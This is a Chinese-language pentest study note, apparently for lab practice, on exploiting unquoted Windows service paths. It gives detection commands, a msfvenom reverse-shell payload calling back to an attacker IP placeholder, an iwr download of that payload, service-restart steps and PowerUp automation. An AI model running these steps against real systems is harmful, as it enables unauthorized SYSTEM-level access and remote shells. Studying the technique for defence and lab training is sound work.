# 💥 未加引號的服務路徑提權 (unquoted-service-path)

本文件說明 Windows 環境中「未加引號的服務路徑 (Unquoted Service Path)」漏洞的成因、檢測方法與利用技巧。

---

## 🔍 漏洞成因與原理

Windows 在啟動系統服務時，若二進位檔案路徑包含**空格**且**未用雙引號 `""` 包覆**（例如 `C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe`），Windows 建立行程時會逐段解析空格，依序嘗試執行下列可能的可執行檔：

1. `C:\Program.exe`
2. `C:\Program Files\Enterprise.exe`
3. `C:\Program Files\Enterprise Apps\Current.exe`
4. `C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe`

如果低權限使用者對上述路徑中任何一個較高層級的目錄具有**寫入權限**（例如對 `C:\Program Files\Enterprise Apps\` 具備寫入權限），攻擊者即可在該處放置同名的惡意程式（例如 `Current.exe`）。當服務重新啟動時，系統便會優先以該服務的權限（通常為 `LocalSystem`）執行惡意程式，實現特權提升。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
```powershell
# PowerShell 列出未加引號且非 Windows 內建路徑的服務
Get-CimInstance -ClassName Win32_Service | Select-Object Name, DisplayName, State, StartName, PathName | Where-Object { $_.PathName -notmatch '^"?C:\\Windows\\' -and $_.PathName -notmatch '"' }
```
```cmd
:: cmd / wmic 檢測指令
wmic service get name,pathname,startname | findstr /i /v "C:\Windows\\" | findstr /i /v """
```

### 2. 檢查目錄寫入權限 (icacls)
逐層檢查路徑目錄的存取控制清單：
```cmd
icacls "C:\"
icacls "C:\Program Files"
icacls "C:\Program Files\Enterprise Apps"
```
> [!NOTE]
> 權限說明：
> - `F`：完全控制 (Full Control)
> - `M`：修改 (Modify)
> - `W`：寫入 (Write)
> - `(OI)`：Object Inherit（套用至子檔案）
> - `(CI)`：Container Inherit（套用至子資料夾）
> - `(IO)`：Inherit Only（僅繼承，不影響當前資料夾）

### 3. 基本利用方法
1. **編譯惡意執行檔**（如反彈 Shell 或新增管理員使用者）：
   ```bash
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI_IP> LPORT=<PORT> -f exe -o Current.exe
   ```
2. **上傳至目標可寫入目錄**：
   ```powershell
   iwr -uri "http://<KALI_IP>:<PORT>/Current.exe" -OutFile "C:\Program Files\Enterprise Apps\Current.exe"
   ```
3. **重新啟動服務**：
   ```powershell
   # 測試是否有手動啟動/停止權限
   Stop-Service GammaService
   Start-Service GammaService
   # 或使用 net 指令
   net stop GammaService && net start GammaService
   ```
   > [!TIP]
   > 若目前帳號無權重啟服務，但服務 `StartMode` 為 `Auto`，且使用者具備 `SeShutdownPrivilege`，可直接重啟系統觸發：`shutdown /r /t 0`

### 4. 使用 PowerUp.ps1 自動化列舉與利用
```powershell
. .\PowerUp.ps1
Get-UnquotedService
Write-ServiceBinary -Name 'GammaService' -Path "C:\Program Files\Enterprise Apps\Current.exe"
Restart-Service GammaService
```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[../Windows手法/Windows 提權]]（在系統中列舉非系統服務時發現 `GammaService`，其執行路徑未加引號且中途目錄 `C:\Program Files\Enterprise Apps\` 允許一般使用者寫入；植入惡意 `Current.exe` 並重啟服務，成功以 `LocalSystem` 權限新增系統管理員帳戶）。
